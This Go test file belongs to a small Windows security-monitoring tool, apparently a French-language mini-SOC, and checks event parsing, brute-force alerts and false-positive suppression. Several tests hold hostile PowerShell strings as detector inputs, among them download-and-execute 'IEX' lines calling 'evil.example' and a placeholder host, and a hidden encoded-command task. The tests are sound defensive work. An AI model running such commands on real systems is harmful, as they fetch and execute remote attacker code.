package main

import (
	"fmt"
	"os"
	"testing"
	"time"
)

const xml4625 = `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Security-Auditing' Guid='{54849625-5478-4994-a5ba-3e3b0328c30d}'/><EventID>4625</EventID><Version>0</Version><Level>0</Level><Task>12544</Task><Opcode>0</Opcode><Keywords>0x8010000000000000</Keywords><TimeCreated SystemTime='%s'/><EventRecordID>%d</EventRecordID><Correlation/><Execution ProcessID='812' ThreadID='9020'/><Channel>Security</Channel><Computer>IT-WOMAN</Computer><Security/></System><EventData><Data Name='SubjectUserSid'>S-1-0-0</Data><Data Name='TargetUserName'>Limsey</Data><Data Name='TargetDomainName'>IT-WOMAN</Data><Data Name='Status'>0xc000006d</Data><Data Name='SubStatus'>0xc000006a</Data><Data Name='LogonType'>3</Data><Data Name='WorkstationName'>KALI</Data><Data Name='IpAddress'>10.10.10.30</Data><Data Name='IpPort'>0</Data></EventData></Event>`

const xml1102 = `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Eventlog' Guid='{fc65ddd8-d6ef-4962-83d5-6e5cfe9ce148}'/><EventID>1102</EventID><TimeCreated SystemTime='2026-11-25T20:00:00.1234567Z'/><EventRecordID>1</EventRecordID><Channel>Security</Channel><Computer>IT-WOMAN</Computer></System><UserData><LogFileCleared xmlns='http://manifests.microsoft.com/win/2004/08/windows/eventlog'><SubjectUserSid>S-1-5-21-1</SubjectUserSid><SubjectUserName>Limsey</SubjectUserName><SubjectDomainName>IT-WOMAN</SubjectDomainName><SubjectLogonId>0x3e7</SubjectLogonId></LogFileCleared></UserData></Event>`

func testApp(t *testing.T) *App {
	dir, _ := os.MkdirTemp("", "soc")
	t.Cleanup(func() { os.RemoveAll(dir) })
	return newApp(dir)
}

func TestParse(t *testing.T) {
	e, err := parseEventXML(fmt.Sprintf(xml4625, "2026-11-25T20:00:00.1234567Z", 42))
	if err != nil {
		t.Fatal(err)
	}
	if e.EventID != 4625 || e.RecordID != 42 || e.Channel != "Security" || e.Data["IpAddress"] != "10.10.10.30" || e.Time.IsZero() {
		t.Fatalf("mauvaise analyse : %+v", e)
	}
	e2, err := parseEventXML(xml1102)
	if err != nil || e2.Data["SubjectUserName"] != "Limsey" {
		t.Fatalf("1102 : %+v %v", e2, err)
	}
	t.Log(summarize(e), "|", summarize(e2))
}

func TestBruteForceAndDedup(t *testing.T) {
	a := testApp(t)
	base := time.Now().Add(-10 * time.Minute).UTC()
	for i := 0; i < 8; i++ {
		e, _ := parseEventXML(fmt.Sprintf(xml4625, base.Add(time.Duration(i)*10*time.Second).Format(time.RFC3339Nano), 100+i))
		a.processEvent(e)
	}
	if len(a.p.Alerts) != 1 || a.p.Alerts[0].RuleID != "BF-01" || a.p.Alerts[0].Count != 4 {
		t.Fatalf("attendu 1 alerte BF-01 x4, obtenu %d %+v", len(a.p.Alerts), a.p.Alerts)
	}
	// Échecs étalés au-delà de la fenêtre : pas d'alerte
	b := testApp(t)
	for i := 0; i < 8; i++ {
		e, _ := parseEventXML(fmt.Sprintf(xml4625, base.Add(time.Duration(i)*2*time.Minute).Format(time.RFC3339Nano), 100+i))
		b.processEvent(e)
	}
	if len(b.p.Alerts) != 0 {
		t.Fatalf("pas d'alerte attendue, obtenu %d", len(b.p.Alerts))
	}
}

func TestDemoScenario(t *testing.T) {
	a := testApp(t)
	a.injectDemo()
	got := map[string]bool{}
	for _, al := range a.p.Alerts {
		got[al.RuleID] = true
	}
	for _, r := range []string{"BF-01", "BF-02", "PROC-06", "ACC-01", "ADM-01", "PS-01", "PROC-02", "SVC-01", "PROC-01", "PROC-05", "PROC-03", "NET-01", "LOG-01"} {
		if !got[r] {
			t.Errorf("règle %s non déclenchée", r)
		}
	}
	for _, al := range a.p.Alerts {
		if al.RuleID == "SVC-01" && al.Severity != "elevee" {
			t.Errorf("service dans Users\\Public devrait être élevé")
		}
	}
	t.Logf("%d alertes", len(a.p.Alerts))
}

func TestNoFalsePositives(t *testing.T) {
	a := testApp(t)
	cmds := []string{
		`"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer`,
		`C:\Windows\System32\svchost.exe -k netsvcs -p -s Schedule`,
		`"C:\Program Files\Microsoft VS Code\Code.exe" --sync`,
		`C:\Windows\System32\rsync.exe -av`,
		`powershell.exe -NoProfile -Command Get-Process`,
		`C:\Program Files\TightVNC\tvnserver.exe -service`,
	}
	for i, c := range cmds {
		e := &Event{Channel: "Security", EventID: 4688, Time: time.Now(), Key: fmt.Sprint(i), Data: map[string]string{"NewProcessName": c, "CommandLine": c}}
		if a.processEvent(e) {
			t.Errorf("faux positif sur : %s → %+v", c, a.p.Alerts[len(a.p.Alerts)-1])
		}
	}
}

func TestQueries(t *testing.T) {
	q := channels[0].queries(500, true)
	t.Log(q)
	if len(q) != 2 {
		t.Fatal("2 requêtes attendues pour Security")
	}
}

func svcEvent(name, path string) *Event {
	return &Event{Channel: "System", EventID: 7045, Time: time.Now(), Key: name, Data: map[string]string{"ServiceName": name, "ImagePath": path}}
}

func TestNoiseReductionV11(t *testing.T) {
	a := testApp(t)
	// Services par utilisateur : ignorés
	for _, n := range []string{"CDPUserSvc_75525", "BluetoothUserService_75525", "cbdhsvc_75525"} {
		if a.processEvent(svcEvent(n, `C:\WINDOWS\system32\svchost.exe -k UnistackSvcGroup`)) {
			t.Errorf("service par utilisateur %s ne devrait pas alerter", n)
		}
	}
	// Pilote Dell : moyenne
	a.processEvent(svcEvent("DBUtilDrv2", `\SystemRoot\System32\drivers\DBUtilDrv2.sys`))
	// Programme installé : faible
	a.processEvent(svcEvent("VBoxSDS", `"C:\Program Files\Oracle\VirtualBox\VBoxSDS.exe"`))
	// Chemin suspect : élevée
	a.processEvent(svcEvent("Updater", `C:\Users\Public\up.exe`))
	sev := map[string]string{}
	for _, al := range a.p.Alerts {
		sev[al.Details["Service"]] = al.Severity
	}
	if sev["DBUtilDrv2"] != "moyenne" || sev["VBoxSDS"] != "faible" || sev["Updater"] != "elevee" {
		t.Errorf("gravités inattendues : %v", sev)
	}
	// Tâches
	n := len(a.p.Alerts)
	a.processEvent(&Event{Channel: "Security", EventID: 4698, Time: time.Now(), Data: map[string]string{"TaskName": `\SoftLanding\S-1-5-21\SoftLandingTask-x`}})
	if len(a.p.Alerts) != n {
		t.Error("tâche SoftLanding ne devrait pas alerter")
	}
	a.processEvent(&Event{Channel: "Security", EventID: 4698, Time: time.Now(), Data: map[string]string{"TaskName": `\Microsoft\Office\Office Serviceability Manager`, "TaskContent": `<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Exec><Command>C:\Program Files\Office\x.exe</Command></Exec></Task>`}})
	a.processEvent(&Event{Channel: "Security", EventID: 4698, Time: time.Now(), Data: map[string]string{"TaskName": `\Updater`, "TaskContent": `<Command>powershell.exe</Command><Arguments>-w hidden -encodedcommand SQBFAFgA</Arguments>`}})
	for _, al := range a.p.Alerts {
		if al.RuleID == "TSK-01" && al.Details["Tâche"] == `\Microsoft\Office\Office Serviceability Manager` && al.Severity != "faible" {
			t.Errorf("tâche Microsoft devrait être faible : %s", al.Severity)
		}
		if al.RuleID == "TSK-01" && al.Details["Tâche"] == `\Updater` && al.Severity != "elevee" {
			t.Errorf("tâche encodée devrait être élevée : %s", al.Severity)
		}
	}
	// PowerShell
	ps := func(txt string) bool {
		return a.processEvent(&Event{Channel: "Microsoft-Windows-PowerShell/Operational", EventID: 4104, Time: time.Now(), Data: map[string]string{"ScriptBlockText": txt}})
	}
	if ps("function Test-Caller { param($CallStack) Invoke-Expression $cmd }") {
		t.Error("Test-Caller ne devrait plus alerter")
	}
	if !ps("IEX (New-Object Net.WebClient).DownloadString('http://x/p.ps1')") || !ps("$c=[Convert]::FromBase64String($b); iex ([Text.Encoding]::UTF8.GetString($c))") {
		t.Error("vrai PowerShell malveillant non détecté")
	}
	if failureText("0xc000006d", "0xc000006e") == "0xc000006e" {
		t.Error("0xc000006e non traduit")
	}
}

func TestSuppressionAndMigration(t *testing.T) {
	a := testApp(t)
	a.raise("NET-02", "TCP/7070", time.Now(), map[string]string{"Port": "7070"}, "", false, "")
	a.p.Suppress = append(a.p.Suppress, Suppression{RuleID: "NET-02", Key: "TCP/7070"})
	a.p.Alerts[0].Status = "faux_positif"
	if a.raise("NET-02", "TCP/7070", time.Now(), map[string]string{"Port": "7070"}, "", false, "") {
		t.Error("activité ignorée a quand même alerté")
	}
	// Migration d'un fichier v1
	dir := a.dataDir
	old := `{"version":1,"nextId":4,"alerts":[
 {"id":1,"ruleId":"SVC-01","severity":"moyenne","status":"nouvelle","details":{"Service":"CDPUserSvc_75525","Exécutable":"C:\\WINDOWS\\system32\\svchost.exe -k UnistackSvcGroup"}},
 {"id":2,"ruleId":"BF-01","severity":"elevee","status":"nouvelle","details":{"Source":"Locale"}},
 {"id":3,"ruleId":"NET-02","severity":"faible","status":"nouvelle","details":{"Port":"135","Processus":"-"}}],
 "knownListen":{"TCP/135/svchost.exe":true},"netBaseline":true}`
	os.WriteFile(dir+"/minisoc-data.json", []byte(old), 0600)
	b := newApp(dir)
	st := map[int]string{}
	for _, al := range b.p.Alerts {
		st[al.ID] = al.Status
	}
	if st[1] != "faux_positif" || st[2] != "nouvelle" || st[3] != "faux_positif" || b.p.Version != dataVersion || b.p.NetBaseline {
		t.Errorf("migration incorrecte : %v v=%d base=%v", st, b.p.Version, b.p.NetBaseline)
	}
}

func TestWindowsPSModule(t *testing.T) {
	script := "function Test-Caller { if ($location -eq '<No file>') { throw 'Invoke-Expression cannot be used in a script' } }\n" +
		"function Invoke-Expression {\n [CmdletBinding(HelpUri='https://go.microsoft.com/fwlink/?LinkID=2097030')]\n param([string]${Command}) }"
	if k := psIndicator(script, ""); k != "" {
		t.Errorf("module PowerShell de Windows signalé à tort : %s", k)
	}
	if psIndicator("iex (iwr https://evil.example/p.ps1)", "") == "" {
		t.Error("téléchargement + IEX non détecté")
	}
}
